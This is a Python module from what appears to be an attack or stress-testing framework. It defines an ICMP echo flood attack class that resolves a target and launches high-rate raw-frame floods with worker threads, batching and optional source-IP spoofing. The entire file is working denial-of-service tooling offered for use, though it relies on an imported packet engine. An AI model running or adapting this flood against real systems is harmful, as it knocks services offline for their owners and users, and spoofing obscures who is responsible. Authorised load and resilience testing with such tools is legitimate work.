from typing import Any

import structlog

from attack.base import BaseAttacker
from engines.packet import make_job, resolve_ipv4, run_job

logger = structlog.get_logger(__name__)


class ICMPFloodAttack(BaseAttacker):
    name = "icmp_flood"
    description = "ICMP echo flood with pre-built raw frames and sendmmsg batches"

    async def run(
        self,
        target: str = "",
        rate: int = 1000,
        packet_size: int = 64,
        threads: int = 10,
        spoof: bool = False,
        source_ip: str | None = None,
        batch: int = 0,
        max_packets: int = 0,
        duration: float = 0.0,
        **kwargs: Any,
    ) -> None:
        if spoof and not source_ip:
            self.session.fail("ICMP spoofing requires an explicit owned source_ip")
            return
        job = make_job(
            vector="icmp",
            target_ip=resolve_ipv4(target),
            rate=rate,
            workers=threads,
            batch=batch,
            spoof=spoof,
            source_ip=source_ip,
            payload_size=packet_size,
            max_packets=max_packets,
            duration=duration,
        )
        await run_job(self.session, job)
